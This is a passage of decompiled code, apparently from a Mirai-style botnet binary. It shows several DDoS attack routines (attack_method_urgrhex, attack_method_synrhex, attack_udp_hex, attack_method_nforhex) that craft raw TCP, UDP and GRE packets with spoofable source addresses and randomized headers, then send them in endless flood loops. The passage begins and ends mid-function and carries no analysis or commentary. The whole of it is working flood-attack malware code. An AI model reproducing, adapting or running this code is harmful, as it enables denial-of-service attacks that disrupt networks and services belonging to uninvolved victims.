               (uint)(iVar15 << 0x18) >> 0x10 | (uint)(iVar15 << 0x10) >> 0x18;
          pbVar23[0x21] = pbVar23[0x21] & 0xef | (bVar5 & 1) << 4;
          *(ushort *)(pbVar23 + 0x16) =
               (ushort)(((uVar14 & 0xffff) << 0x18) >> 0x10) | (ushort)(byte)(uVar14 >> 8);
          pbVar23[0x21] = pbVar23[0x21] & 0xf7 | (bVar6 & 1) << 3;
          pbVar23[0x21] = pbVar23[0x21] & 0xfb | (bVar7 & 1) << 2;
          pbVar23[0x21] = pbVar23[0x21] & 0xfd | (bVar8 & 1) << 1;
          pbVar23[0x21] = bVar9 & 1 | pbVar23[0x21] & 0xfe;
          pbVar23[0x28] = 2;
          pbVar23[0x29] = 4;
          uVar20 = rand_next();
          iVar18 = ((uVar20 & 0xf) + 0x578) * 0x10000;
          *(ushort *)(pbVar23 + 0x2a) =
               (ushort)((uint)iVar18 >> 8) | (ushort)(byte)((uint)iVar18 >> 0x18);
          pbVar23[0x2c] = 4;
          pbVar23[0x2e] = 8;
          pbVar23[0x2f] = 10;
          pbVar23[0x2d] = 2;
          uVar22 = rand_next();
          pbVar23[0x3b] = 6;
          *(undefined4 *)(pbVar23 + 0x30) = uVar22;
          pbVar23[0x34] = 0;
          pbVar23[0x35] = 0;
          pbVar23[0x36] = 0;
          pbVar23[0x37] = 0;
          pbVar23[0x38] = 1;
          pbVar23[0x3a] = 3;
          pbVar23[0x39] = 3;
          local_2c[0] = local_2c[0] + 1;
        } while (local_2c[0] < (int)param_1);
      }
      do {
        do {
        } while (param_1 == 0);
        do {
          local_2c[0] = 0;
          do {
            iVar18 = local_2c[0] * 0x18 + param_2;
            pvVar19 = *(void **)((int)pvVar11 + local_2c[0] * 4);
            if (*(byte *)(iVar18 + 0x14) < 0x20) {
              uVar24 = *(uint *)(iVar18 + 0x10);
              uVar20 = rand_next();
              uVar20 = (uVar24 >> 0x18 | (uVar24 & 0xff0000) >> 8 | (uVar24 & 0xff00) << 8 |
                       uVar24 << 0x18) + (uVar20 >> *(sbyte *)(local_2c[0] * 0x18 + param_2 + 0x14))
              ;
              *(uint *)((int)pvVar19 + 0x10) =
                   uVar20 >> 0x18 | (uVar20 & 0xff0000) >> 8 | (uVar20 & 0xff00) << 8 |
                   uVar20 * 0x1000000;
            }
            if (iVar17 == -1) {
              uVar22 = rand_next();
              *(undefined4 *)((int)pvVar19 + 0xc) = uVar22;
            }
            if ((uVar12 & 0xffff) == 0xffff) {
              uVar10 = rand_next();
              *(undefined2 *)((int)pvVar19 + 4) = uVar10;
            }
            if ((uVar13 & 0xffff) == 0xffff) {
              uVar10 = rand_next();
              *(undefined2 *)((int)pvVar19 + 0x14) = uVar10;
            }
            if ((uVar14 & 0xffff) == 0xffff) {
              uVar10 = rand_next();
              *(undefined2 *)((int)pvVar19 + 0x16) = uVar10;
            }
            if (iVar15 == 0xffff) {
              uVar22 = rand_next();
              *(undefined4 *)((int)pvVar19 + 0x18) = uVar22;
            }
            if (iVar16 == 0xffff) {
              uVar22 = rand_next();
              *(undefined4 *)((int)pvVar19 + 0x1c) = uVar22;
            }
            if (bVar4 != 0) {
              uVar10 = rand_next();
              *(undefined2 *)((int)pvVar19 + 0x26) = uVar10;
            }
            *(undefined2 *)((int)pvVar19 + 10) = 0;
            uVar10 = checksum_generic(pvVar19,0x14);
            *(undefined2 *)((int)pvVar19 + 10) = uVar10;
            *(undefined2 *)((int)pvVar19 + 0x24) = 0;
            uVar10 = checksum_tcpudp(pvVar19,(int)pvVar19 + 0x14,0x2800,0x28);
            *(undefined2 *)((int)pvVar19 + 0x24) = uVar10;
            __addr = (sockaddr *)(local_2c[0] * 0x18 + param_2);
            *(undefined2 *)__addr->sa_data = *(undefined2 *)((int)pvVar19 + 0x16);
            sendto(__fd,pvVar19,0x3c,0x4000,__addr,0x10);
            local_2c[0] = local_2c[0] + 1;
          } while (local_2c[0] < (int)param_1);
        } while (param_1 != 0);
      } while( true );
    }
    close(__fd);
  }
  return;
}

// ---- attack_method_urgrhex @ 0000b90c ----
void attack_method_urgrhex(size_t param_1,int param_2,undefined4 param_3,undefined4 param_4)

{
  byte bVar1;
  byte bVar2;
  char cVar3;
  byte bVar4;
  byte bVar5;
  byte bVar6;
  byte bVar7;
  byte bVar8;
  byte bVar9;
  undefined2 uVar10;
  void *pvVar11;
  uint uVar12;
  uint uVar13;
  uint uVar14;
  int iVar15;
  int iVar16;
  int iVar17;
  int __fd;
  int iVar18;
  void *pvVar19;
  uint uVar20;
  ushort uVar21;
  undefined4 uVar22;
  byte *pbVar23;
  uint uVar24;
  sockaddr *__addr;
  int local_2c [2];
  
  pvVar11 = calloc(param_1,4);
  bVar1 = attack_get_opt_int(param_3,param_4,2,0);
  uVar12 = attack_get_opt_int(param_3,param_4,3,0xffff);
  bVar2 = attack_get_opt_int(param_3,param_4,4,0x40);
  cVar3 = attack_get_opt_int(param_3,param_4,5,1);
  uVar13 = attack_get_opt_int(param_3,param_4,6,0xffff);
  uVar14 = attack_get_opt_int(param_3,param_4,7,0xffff);
  iVar15 = attack_get_opt_int(param_3,param_4,0x11,0xffff);
  iVar16 = attack_get_opt_int(param_3,param_4,0x12,0);
  bVar4 = attack_get_opt_int(param_3,param_4,0xb,1);
  bVar5 = attack_get_opt_int(param_3,param_4,0xc,0);
  bVar6 = attack_get_opt_int(param_3,param_4,0xd,0);
  bVar7 = attack_get_opt_int(param_3,param_4,0xe,0);
  bVar8 = attack_get_opt_int(param_3,param_4,0xf,0);
  bVar9 = attack_get_opt_int(param_3,param_4,0x10,0);
  iVar17 = attack_get_opt_ip(param_3,param_4,0x14,*DAT_0000bfbc);
  __fd = socket(2,3,6);
  if (__fd != -1) {
    local_2c[0] = 1;
    iVar18 = setsockopt(__fd,0,3,local_2c,4);
    if (iVar18 != -1) {
      local_2c[0] = 0;
      if (param_1 != 0) {
        do {
          rand();
          iVar18 = local_2c[0];
          pvVar19 = calloc(0xffff,1);
          *(void **)((int)pvVar11 + iVar18 * 4) = pvVar19;
          pbVar23 = *(byte **)((int)pvVar11 + local_2c[0] * 4);
          *pbVar23 = *pbVar23 & 0x4f | 0x40;
          *pbVar23 = *pbVar23 & 0xf5 | 5;
          pbVar23[1] = bVar1;
          pbVar23[8] = bVar2;
          pbVar23[2] = 0;
          pbVar23[3] = 0x3c;
          uVar21 = (ushort)bVar2;
          if (cVar3 != '\0') {
            uVar21 = 0x40;
          }
          pbVar23[9] = 6;
          if (cVar3 != '\0') {
            *(ushort *)(pbVar23 + 6) = uVar21;
          }
          *(int *)(pbVar23 + 0xc) = iVar17;
          uVar22 = *(undefined4 *)(local_2c[0] * 0x18 + param_2 + 0x10);
          *(ushort *)(pbVar23 + 4) = (ushort)(byte)(uVar12 >> 8) | (ushort)((uVar12 & 0xff) << 8);
          *(undefined4 *)(pbVar23 + 0x10) = uVar22;
          *(ushort *)(pbVar23 + 0x14) =
               (ushort)(((uVar13 & 0xffff) << 0x18) >> 0x10) | (ushort)(byte)(uVar13 >> 8);
          pbVar23[0x20] = pbVar23[0x20] & 0xaf | 0xa0;
          pbVar23[0x21] = pbVar23[0x21] & 0xdf | (bVar4 & 1) << 5;
          *(uint *)(pbVar23 + 0x18) =
               (uint)(iVar15 << 0x18) >> 0x10 | (uint)(iVar15 << 0x10) >> 0x18;
          pbVar23[0x21] = pbVar23[0x21] & 0xef | (bVar5 & 1) << 4;
          *(ushort *)(pbVar23 + 0x16) =
               (ushort)(((uVar14 & 0xffff) << 0x18) >> 0x10) | (ushort)(byte)(uVar14 >> 8);
          pbVar23[0x21] = pbVar23[0x21] & 0xf7 | (bVar6 & 1) << 3;
          pbVar23[0x21] = pbVar23[0x21] & 0xfb | (bVar7 & 1) << 2;
          pbVar23[0x21] = pbVar23[0x21] & 0xfd | (bVar8 & 1) << 1;
          pbVar23[0x21] = bVar9 & 1 | pbVar23[0x21] & 0xfe;
          pbVar23[0x28] = 2;
          pbVar23[0x29] = 4;
          uVar20 = rand_next();
          iVar18 = ((uVar20 & 0xf) + 0x578) * 0x10000;
          *(ushort *)(pbVar23 + 0x2a) =
               (ushort)((uint)iVar18 >> 8) | (ushort)(byte)((uint)iVar18 >> 0x18);
          pbVar23[0x2c] = 4;
          pbVar23[0x2e] = 8;
          pbVar23[0x2f] = 10;
          pbVar23[0x2d] = 2;
          uVar22 = rand_next();
          pbVar23[0x3b] = 6;
          *(undefined4 *)(pbVar23 + 0x30) = uVar22;
          pbVar23[0x34] = 0;
          pbVar23[0x35] = 0;
          pbVar23[0x36] = 0;
          pbVar23[0x37] = 0;
          pbVar23[0x38] = 1;
          pbVar23[0x3a] = 3;
          pbVar23[0x39] = 3;
          local_2c[0] = local_2c[0] + 1;
        } while (local_2c[0] < (int)param_1);
      }
      do {
        do {
        } while (param_1 == 0);
        do {
          local_2c[0] = 0;
          do {
            iVar18 = local_2c[0] * 0x18 + param_2;
            pvVar19 = *(void **)((int)pvVar11 + local_2c[0] * 4);
            if (*(byte *)(iVar18 + 0x14) < 0x20) {
              uVar24 = *(uint *)(iVar18 + 0x10);
              uVar20 = rand_next();
              uVar20 = (uVar24 >> 0x18 | (uVar24 & 0xff0000) >> 8 | (uVar24 & 0xff00) << 8 |
                       uVar24 << 0x18) + (uVar20 >> *(sbyte *)(local_2c[0] * 0x18 + param_2 + 0x14))
              ;
              *(uint *)((int)pvVar19 + 0x10) =
                   uVar20 >> 0x18 | (uVar20 & 0xff0000) >> 8 | (uVar20 & 0xff00) << 8 |
                   uVar20 * 0x1000000;
            }
            if (iVar17 == -1) {
              uVar22 = rand_next();
              *(undefined4 *)((int)pvVar19 + 0xc) = uVar22;
            }
            if ((uVar12 & 0xffff) == 0xffff) {
              uVar10 = rand_next();
              *(undefined2 *)((int)pvVar19 + 4) = uVar10;
            }
            if ((uVar13 & 0xffff) == 0xffff) {
              uVar10 = rand_next();
              *(undefined2 *)((int)pvVar19 + 0x14) = uVar10;
            }
            if ((uVar14 & 0xffff) == 0xffff) {
              uVar10 = rand_next();
              *(undefined2 *)((int)pvVar19 + 0x16) = uVar10;
            }
            if (iVar15 == 0xffff) {
              uVar22 = rand_next();
              *(undefined4 *)((int)pvVar19 + 0x18) = uVar22;
            }
            if (iVar16 == 0xffff) {
              uVar22 = rand_next();
              *(undefined4 *)((int)pvVar19 + 0x1c) = uVar22;
            }
            if (bVar4 != 0) {
              uVar10 = rand_next();
              *(undefined2 *)((int)pvVar19 + 0x26) = uVar10;
            }
            *(undefined2 *)((int)pvVar19 + 10) = 0;
            uVar10 = checksum_generic(pvVar19,0x14);
            *(undefined2 *)((int)pvVar19 + 10) = uVar10;
            *(undefined2 *)((int)pvVar19 + 0x24) = 0;
            uVar10 = checksum_tcpudp(pvVar19,(int)pvVar19 + 0x14,0x2800,0x28);
            *(undefined2 *)((int)pvVar19 + 0x24) = uVar10;
            __addr = (sockaddr *)(local_2c[0] * 0x18 + param_2);
            *(undefined2 *)__addr->sa_data = *(undefined2 *)((int)pvVar19 + 0x16);
            sendto(__fd,pvVar19,0x3c,0x4000,__addr,0x10);
            local_2c[0] = local_2c[0] + 1;
          } while (local_2c[0] < (int)param_1);
        } while (param_1 != 0);
      } while( true );
    }
    close(__fd);
  }
  return;
}

// ---- attack_method_synrhex @ 0000bfc0 ----
void attack_method_synrhex(size_t param_1,int param_2,undefined4 param_3,undefined4 param_4)

{
  byte bVar1;
  byte bVar2;
  char cVar3;
  byte bVar4;
  byte bVar5;
  byte bVar6;
  byte bVar7;
  byte bVar8;
  byte bVar9;
  undefined2 uVar10;
  void *pvVar11;
  uint uVar12;
  uint uVar13;
  uint uVar14;
  int iVar15;
  int iVar16;
  int iVar17;
  int __fd;
  int iVar18;
  void *pvVar19;
  uint uVar20;
  ushort uVar21;
  undefined4 uVar22;
  byte *pbVar23;
  uint uVar24;
  sockaddr *__addr;
  int local_2c [2];
  
  pvVar11 = calloc(param_1,4);
  bVar1 = attack_get_opt_int(param_3,param_4,2,0);
  uVar12 = attack_get_opt_int(param_3,param_4,3,0xffff);
  bVar2 = attack_get_opt_int(param_3,param_4,4,0x40);
  cVar3 = attack_get_opt_int(param_3,param_4,5,1);
  uVar13 = attack_get_opt_int(param_3,param_4,6,0xffff);
  uVar14 = attack_get_opt_int(param_3,param_4,7,0xffff);
  iVar15 = attack_get_opt_int(param_3,param_4,0x11,0xffff);
  iVar16 = attack_get_opt_int(param_3,param_4,0x12,0);
  bVar4 = attack_get_opt_int(param_3,param_4,0xb,0);
  bVar5 = attack_get_opt_int(param_3,param_4,0xc,0);
  bVar6 = attack_get_opt_int(param_3,param_4,0xd,0);
  bVar7 = attack_get_opt_int(param_3,param_4,0xe,0);
  bVar8 = attack_get_opt_int(param_3,param_4,0xf,1);
  bVar9 = attack_get_opt_int(param_3,param_4,0x10,0);
  iVar17 = attack_get_opt_ip(param_3,param_4,0x14,*DAT_0000c670);
  __fd = socket(2,3,6);
  if (__fd != -1) {
    local_2c[0] = 1;
    iVar18 = setsockopt(__fd,0,3,local_2c,4);
    if (iVar18 != -1) {
      local_2c[0] = 0;
      if (param_1 != 0) {
        do {
          rand();
          iVar18 = local_2c[0];
          pvVar19 = calloc(0xffff,1);
          *(void **)((int)pvVar11 + iVar18 * 4) = pvVar19;
          pbVar23 = *(byte **)((int)pvVar11 + local_2c[0] * 4);
          *pbVar23 = *pbVar23 & 0x4f | 0x40;
          *pbVar23 = *pbVar23 & 0xf5 | 5;
          pbVar23[1] = bVar1;
          pbVar23[8] = bVar2;
          pbVar23[2] = 0;
          pbVar23[3] = 0x3c;
          uVar21 = (ushort)bVar2;
          if (cVar3 != '\0') {
            uVar21 = 0x40;
          }
          pbVar23[9] = 6;
          if (cVar3 != '\0') {
            *(ushort *)(pbVar23 + 6) = uVar21;
          }
          *(int *)(pbVar23 + 0xc) = iVar17;
          uVar22 = *(undefined4 *)(local_2c[0] * 0x18 + param_2 + 0x10);
          *(ushort *)(pbVar23 + 4) = (ushort)(byte)(uVar12 >> 8) | (ushort)((uVar12 & 0xff) << 8);
          *(undefined4 *)(pbVar23 + 0x10) = uVar22;
          *(ushort *)(pbVar23 + 0x14) =
               (ushort)(((uVar13 & 0xffff) << 0x18) >> 0x10) | (ushort)(byte)(uVar13 >> 8);
          pbVar23[0x20] = pbVar23[0x20] & 0xaf | 0xa0;
          pbVar23[0x21] = pbVar23[0x21] & 0xdf | (bVar4 & 1) << 5;
          *(uint *)(pbVar23 + 0x18) =
               (uint)(iVar15 << 0x18) >> 0x10 | (uint)(iVar15 << 0x10) >> 0x18;
          pbVar23[0x21] = pbVar23[0x21] & 0xef | (bVar5 & 1) << 4;
          *(ushort *)(pbVar23 + 0x16) =
               (ushort)(((uVar14 & 0xffff) << 0x18) >> 0x10) | (ushort)(byte)(uVar14 >> 8);
          pbVar23[0x21] = pbVar23[0x21] & 0xf7 | (bVar6 & 1) << 3;
          pbVar23[0x21] = pbVar23[0x21] & 0xfb | (bVar7 & 1) << 2;
          pbVar23[0x21] = pbVar23[0x21] & 0xfd | (bVar8 & 1) << 1;
          pbVar23[0x21] = bVar9 & 1 | pbVar23[0x21] & 0xfe;
          pbVar23[0x28] = 2;
          pbVar23[0x29] = 4;
          uVar20 = rand_next();
          iVar18 = ((uVar20 & 0xf) + 0x578) * 0x10000;
          *(ushort *)(pbVar23 + 0x2a) =
               (ushort)((uint)iVar18 >> 8) | (ushort)(byte)((uint)iVar18 >> 0x18);
          pbVar23[0x2c] = 4;
          pbVar23[0x2e] = 8;
          pbVar23[0x2f] = 10;
          pbVar23[0x2d] = 2;
          uVar22 = rand_next();
          pbVar23[0x3b] = 6;
          *(undefined4 *)(pbVar23 + 0x30) = uVar22;
          pbVar23[0x34] = 0;
          pbVar23[0x35] = 0;
          pbVar23[0x36] = 0;
          pbVar23[0x37] = 0;
          pbVar23[0x38] = 1;
          pbVar23[0x3a] = 3;
          pbVar23[0x39] = 3;
          local_2c[0] = local_2c[0] + 1;
        } while (local_2c[0] < (int)param_1);
      }
      do {
        do {
        } while (param_1 == 0);
        do {
          local_2c[0] = 0;
          do {
            iVar18 = local_2c[0] * 0x18 + param_2;
            pvVar19 = *(void **)((int)pvVar11 + local_2c[0] * 4);
            if (*(byte *)(iVar18 + 0x14) < 0x20) {
              uVar24 = *(uint *)(iVar18 + 0x10);
              uVar20 = rand_next();
              uVar20 = (uVar24 >> 0x18 | (uVar24 & 0xff0000) >> 8 | (uVar24 & 0xff00) << 8 |
                       uVar24 << 0x18) + (uVar20 >> *(sbyte *)(local_2c[0] * 0x18 + param_2 + 0x14))
              ;
              *(uint *)((int)pvVar19 + 0x10) =
                   uVar20 >> 0x18 | (uVar20 & 0xff0000) >> 8 | (uVar20 & 0xff00) << 8 |
                   uVar20 * 0x1000000;
            }
            if (iVar17 == -1) {
              uVar22 = rand_next();
              *(undefined4 *)((int)pvVar19 + 0xc) = uVar22;
            }
            if ((uVar12 & 0xffff) == 0xffff) {
              uVar10 = rand_next();
              *(undefined2 *)((int)pvVar19 + 4) = uVar10;
            }
            if ((uVar13 & 0xffff) == 0xffff) {
              uVar10 = rand_next();
              *(undefined2 *)((int)pvVar19 + 0x14) = uVar10;
            }
            if ((uVar14 & 0xffff) == 0xffff) {
              uVar10 = rand_next();
              *(undefined2 *)((int)pvVar19 + 0x16) = uVar10;
            }
            if (iVar15 == 0xffff) {
              uVar22 = rand_next();
              *(undefined4 *)((int)pvVar19 + 0x18) = uVar22;
            }
            if (iVar16 == 0xffff) {
              uVar22 = rand_next();
              *(undefined4 *)((int)pvVar19 + 0x1c) = uVar22;
            }
            if (bVar4 != 0) {
              uVar10 = rand_next();
              *(undefined2 *)((int)pvVar19 + 0x26) = uVar10;
            }
            *(undefined2 *)((int)pvVar19 + 10) = 0;
            uVar10 = checksum_generic(pvVar19,0x14);
            *(undefined2 *)((int)pvVar19 + 10) = uVar10;
            *(undefined2 *)((int)pvVar19 + 0x24) = 0;
            uVar10 = checksum_tcpudp(pvVar19,(int)pvVar19 + 0x14,0x2800,0x28);
            *(undefined2 *)((int)pvVar19 + 0x24) = uVar10;
            __addr = (sockaddr *)(local_2c[0] * 0x18 + param_2);
            *(undefined2 *)__addr->sa_data = *(undefined2 *)((int)pvVar19 + 0x16);
            sendto(__fd,pvVar19,0x3c,0x4000,__addr,0x10);
            local_2c[0] = local_2c[0] + 1;
          } while (local_2c[0] < (int)param_1);
        } while (param_1 != 0);
      } while( true );
    }
    close(__fd);
  }
  return;
}

// ---- attack_udp_hex @ 0000c674 ----

void attack_udp_hex(size_t param_1,int param_2,undefined4 param_3,undefined4 param_4)

{
  char cVar1;
  ushort uVar2;
  undefined2 uVar3;
  void *pvVar4;
  void *pvVar5;
  uint uVar6;
  uint uVar7;
  int iVar8;
  void *pvVar9;
  uint extraout_r2;
  uint uVar10;
  sockaddr *__addr;
  size_t sVar11;
  int iVar12;
  bool bVar13;
  ushort local_440;
  int local_43c;
  undefined4 auStack_438 [256];
  sockaddr local_38;
  
  pvVar4 = calloc(param_1,4);
  pvVar5 = calloc(param_1,4);
  uVar2 = attack_get_opt_int(param_3,param_4,7,0xffff);
  uVar6 = attack_get_opt_int(param_3,param_4,6,0xffff);
  uVar7 = attack_get_opt_int(param_3,param_4,0,0x5b2);
  cVar1 = attack_get_opt_int(param_3,param_4,1,1);
  bVar13 = (uVar6 & 0xffff) != 0xffff;
  uVar10 = extraout_r2;
  if (bVar13) {
    uVar10 = uVar6 & 0xff;
  }
  local_38.sa_data[10] = '\0';
  local_38.sa_data[0xb] = '\0';
  local_38.sa_data[0xc] = '\0';
  local_38.sa_data[0xd] = '\0';
  local_38.sa_family = 0;
  local_38.sa_data[0] = '\0';
  local_38.sa_data[1] = '\0';
  local_38.sa_data[2] = '\0';
  local_38.sa_data[3] = '\0';
  local_38.sa_data[4] = '\0';
  local_38.sa_data[5] = '\0';
  local_38.sa_data[6] = '\0';
  local_38.sa_data[7] = '\0';
  local_38.sa_data[8] = '\0';
  local_38.sa_data[9] = '\0';
  if (bVar13) {
    local_440 = (ushort)(byte)(uVar6 >> 8) | (ushort)(uVar10 << 8);
  }
  else {
    local_440 = rand_next();
  }
  if (param_1 != 0) {
    sVar11 = 0;
    iVar12 = 0;
    local_43c = 0;
    do {
      pvVar9 = calloc(0xffff,1);
      *(void **)(local_43c + (int)pvVar4) = pvVar9;
      if (uVar2 == 0xffff) {
        uVar3 = rand_next();
        *(undefined2 *)(param_2 + iVar12 + 2) = uVar3;
      }
      else {
        *(ushort *)(param_2 + iVar12 + 2) = uVar2 >> 8 | uVar2 << 8;
      }
      __addr = (sockaddr *)(param_2 + iVar12);
      iVar8 = socket(2,2,0);
      sVar11 = sVar11 + 1;
      iVar12 = iVar12 + 0x18;
      *(int *)(local_43c + (int)pvVar5) = iVar8;
      if (iVar8 == -1) {
        return;
      }
      local_38.sa_data[2] = '\0';
      local_38.sa_data[3] = '\0';
      local_38.sa_data[4] = '\0';
      local_38.sa_data[5] = '\0';
      local_38.sa_data._0_2_ = local_440;
      local_38.sa_family = 2;
      bind(iVar8,&local_38,0x10);
      if ((byte)__addr[1].sa_data[2] < 0x20) {
        uVar6._0_2_ = __addr[1].sa_family;
        uVar6._2_1_ = __addr[1].sa_data[0];
        uVar6._3_1_ = __addr[1].sa_data[1];
        uVar10 = rand_next();
        uVar10 = (uVar6 >> 0x18 | (uVar6 & 0xff0000) >> 8 | (uVar6 & 0xff00) << 8 | uVar6 << 0x18) +
                 (uVar10 >> __addr[1].sa_data[2]);
        *(uint *)(__addr->sa_data + 2) =
             uVar10 >> 0x18 | (uVar10 & 0xff0000) >> 8 | (uVar10 & 0xff00) << 8 | uVar10 * 0x1000000
        ;
      }
      connect(*(int *)(local_43c + (int)pvVar5),__addr,0x10);
      local_43c = local_43c + 4;
    } while (sVar11 != param_1);
  }
  iVar12 = 0;
  do {
    while ((int)param_1 <= iVar12) {
      iVar12 = 0;
    }
    memcpy(auStack_438,DAT_0000c934,0x400);
    iVar8 = rand();
    pvVar4 = (void *)auStack_438[iVar8 % 0x100];
    if (cVar1 != '\0') {
      rand();
    }
    send(*(int *)((int)pvVar5 + iVar12 * 4),pvVar4,uVar7 & 0xffff,0x4000);
    iVar12 = iVar12 + 1;
  } while( true );
}

// ---- attack_method_nforhex @ 0000c938 ----

void attack_method_nforhex(size_t param_1,int param_2,undefined4 param_3,undefined4 param_4)

{
  uint uVar1;
  uint uVar2;
  uint uVar3;
  byte bVar4;
  byte bVar5;
  char cVar6;
  char cVar7;
  char cVar8;
  undefined2 uVar9;
  short sVar10;
  void *pvVar11;
  uint uVar12;
  uint uVar13;
  uint uVar14;
  int iVar15;
  int iVar16;
  int __fd;
  int iVar17;
  void *pvVar18;
  int iVar19;
  undefined4 uVar20;
  ushort uVar21;
  undefined4 extraout_r3;
  byte *pbVar22;
  undefined4 uVar23;
  sockaddr *__addr;
  bool bVar24;
  int local_484;
  size_t local_480;
  undefined4 auStack_438 [256];
  undefined4 local_38;
  undefined4 local_34;
  undefined4 local_30;
  int local_2c [2];
  
  pvVar11 = calloc(param_1,4);
  bVar4 = attack_get_opt_int(param_3,param_4,2,0);
  uVar12 = attack_get_opt_int(param_3,param_4,3,0xffff);
  bVar5 = attack_get_opt_int(param_3,param_4,4,0x40);
  cVar6 = attack_get_opt_int(param_3,param_4,5,1);
  uVar13 = attack_get_opt_int(param_3,param_4,6,0xffff);
  uVar14 = attack_get_opt_int(param_3,param_4,7,0xffff);
  iVar15 = attack_get_opt_int(param_3,param_4,0,0x200);
  cVar7 = attack_get_opt_int(param_3,param_4,1,1);
  cVar8 = attack_get_opt_int(param_3,param_4,0x13,0);
  iVar16 = attack_get_opt_int(param_3,param_4,0x14,*DAT_0000d018);
  __fd = socket(2,3,6);
  if (__fd != -1) {
    local_2c[0] = 1;
    iVar17 = setsockopt(__fd,0,3,local_2c,4);
    if (iVar17 != -1) {
      uVar1 = uVar12 & 0xffff;
      uVar2 = uVar13 & 0xffff;
      uVar3 = uVar14 & 0xffff;
      local_2c[0] = 0;
      if (param_1 != 0) {
        iVar17 = iVar15 * 0x10000;
        do {
          iVar19 = local_2c[0];
          pvVar18 = calloc(0x5e6,4);
          *(void **)((int)pvVar11 + iVar19 * 4) = pvVar18;
          pbVar22 = *(byte **)((int)pvVar11 + local_2c[0] * 4);
          *pbVar22 = *pbVar22 & 0x4f | 0x40;
          *pbVar22 = *pbVar22 & 0xf5 | 5;
          bVar24 = cVar6 != '\0';
          pbVar22[1] = bVar4;
          if (bVar24) {
            pbVar22[6] = 0x40;
            pbVar22[7] = 0;
          }
          pbVar22[9] = 0x2f;
          pbVar22[8] = bVar5;
          *(int *)(pbVar22 + 0xc) = iVar16;
          *(undefined4 *)(pbVar22 + 0x10) = *(undefined4 *)(local_2c[0] * 0x18 + param_2 + 0x10);
          *(ushort *)(pbVar22 + 2) =
               (ushort)((uint)((iVar17 + 0x420000) * 0x100) >> 0x10) |
               (ushort)(byte)((uint)(iVar17 + 0x420000) >> 0x18);
          *(ushort *)(pbVar22 + 4) = (ushort)((uVar1 << 0x18) >> 0x10) | (ushort)(byte)(uVar12 >> 8)
          ;
          pbVar22[0x16] = 0x65;
          pbVar22[0x17] = 0x58;
          pbVar22[0x25] = 0;
          pbVar22[0x24] = 8;
          pbVar22[0x26] = pbVar22[0x26] & 0x4f | 0x40;
          pbVar22[0x26] = pbVar22[0x26] & 0xf5 | 5;
          pbVar22[0x27] = bVar4;
          uVar21 = (ushort)bVar4;
          if (bVar24) {
            uVar21 = 0x40;
          }
          *(ushort *)(pbVar22 + 0x28) =
               (ushort)((uint)(iVar17 + 0x1c0000) >> 8) |
               (ushort)(byte)((uint)(iVar17 + 0x1c0000) >> 0x18);
          *(ushort *)(pbVar22 + 0x2a) =
               (ushort)((~uVar1 << 0x18) >> 0x10) | (ushort)(byte)(~uVar1 >> 8);
          if (bVar24) {
            *(ushort *)(pbVar22 + 0x2c) = uVar21;
          }
          pbVar22[0x2e] = bVar5;
          pbVar22[0x2f] = 0x11;
          iVar19 = rand_next();
          if (cVar8 == '\0') {
            *(uint *)(pbVar22 + 0x36) = ~(iVar19 - 0x400U);
          }
          else {
            *(undefined4 *)(pbVar22 + 0x36) = *(undefined4 *)(pbVar22 + 0x10);
          }
          *(int *)(pbVar22 + 0x32) = iVar19;
          local_2c[0] = local_2c[0] + 1;
          *(ushort *)(pbVar22 + 0x3e) =
               (ushort)((uint)((iVar17 + 0x80000) * 0x100) >> 0x10) |
               (ushort)(byte)((uint)(iVar17 + 0x80000) >> 0x18);
          *(ushort *)(pbVar22 + 0x3a) =
               (ushort)((uVar2 << 0x18) >> 0x10) | (ushort)(byte)(uVar13 >> 8);
          *(ushort *)(pbVar22 + 0x3c) =
               (ushort)((uVar3 << 0x18) >> 0x10) | (ushort)(byte)(uVar14 >> 8);
        } while (local_2c[0] < (int)param_1);
      }
      do {
        do {
          local_480 = iVar15 + 0x42;
          local_484 = iVar15 + 8;
          local_2c[0] = 0;
        } while (param_1 == 0);
        do {
          pvVar18 = *(void **)((int)pvVar11 + local_2c[0] * 4);
          memcpy(auStack_438,DAT_0000d01c,0x400);
          iVar17 = rand();
          iVar19 = local_2c[0] * 0x18 + param_2;
          uVar23 = auStack_438[iVar17 % 0x100];
          if (*(byte *)(iVar19 + 0x14) < 0x20) {
            uVar13 = *(uint *)(iVar19 + 0x10);
            uVar12 = rand_next();
            uVar12 = (uVar13 >> 0x18 | (uVar13 & 0xff0000) >> 8 | (uVar13 & 0xff00) << 8 |
                     uVar13 << 0x18) + (uVar12 >> *(sbyte *)(local_2c[0] * 0x18 + param_2 + 0x14));
            *(uint *)((int)pvVar18 + 0x10) =
                 uVar12 >> 0x18 | (uVar12 & 0xff0000) >> 8 | (uVar12 & 0xff00) << 8 |
                 uVar12 * 0x1000000;
            if (iVar16 == -1) goto LAB_0000cf54;
LAB_0000cd9c:
            if (uVar1 != 0xffff) goto LAB_0000cdb0;
LAB_0000cf70:
            sVar10 = rand_next();
            *(short *)((int)pvVar18 + 4) = sVar10;
            *(ushort *)((int)pvVar18 + 0x2a) = ~(sVar10 - 1000U);
            if (uVar2 == 0xffff) goto LAB_0000cf98;
LAB_0000cdbc:
            if (uVar3 != 0xffff) goto LAB_0000cdc8;
LAB_0000cfac:
            uVar9 = rand_next();
            uVar20 = extraout_r3;
            if (cVar8 != '\0') {
              uVar20 = *(undefined4 *)((int)pvVar18 + 0x10);
            }
            *(undefined2 *)((int)pvVar18 + 0x3c) = uVar9;
            if (cVar8 == '\0') goto LAB_0000cfc8;
            *(undefined4 *)((int)pvVar18 + 0x36) = uVar20;
          }
          else {
            if (iVar16 != -1) goto LAB_0000cd9c;
LAB_0000cf54:
            uVar20 = rand_next();
            *(undefined4 *)((int)pvVar18 + 0xc) = uVar20;
            if (uVar1 == 0xffff) goto LAB_0000cf70;
LAB_0000cdb0:
            if (uVar2 != 0xffff) goto LAB_0000cdbc;
LAB_0000cf98:
            uVar9 = rand_next();
            *(undefined2 *)((int)pvVar18 + 0x3a) = uVar9;
            if (uVar3 == 0xffff) goto LAB_0000cfac;
LAB_0000cdc8:
            if (cVar8 == '\0') {
LAB_0000cfc8:
              uVar20 = rand_next();
              *(undefined4 *)((int)pvVar18 + 0x36) = uVar20;
            }
            else {
              *(undefined4 *)((int)pvVar18 + 0x36) = *(undefined4 *)((int)pvVar18 + 0x10);
            }
          }
          local_30 = rand_next();
          local_34 = rand_next();
          local_38 = rand_next();
          util_memcpy((int)pvVar18 + 0x18,&local_30,4);
          util_memcpy((int)pvVar18 + 0x1e,&local_34,4);
          util_memcpy((int)pvVar18 + 0x1c,&local_38,2);
          util_memcpy((int)pvVar18 + 0x22,(int)&local_38 + 2,2);
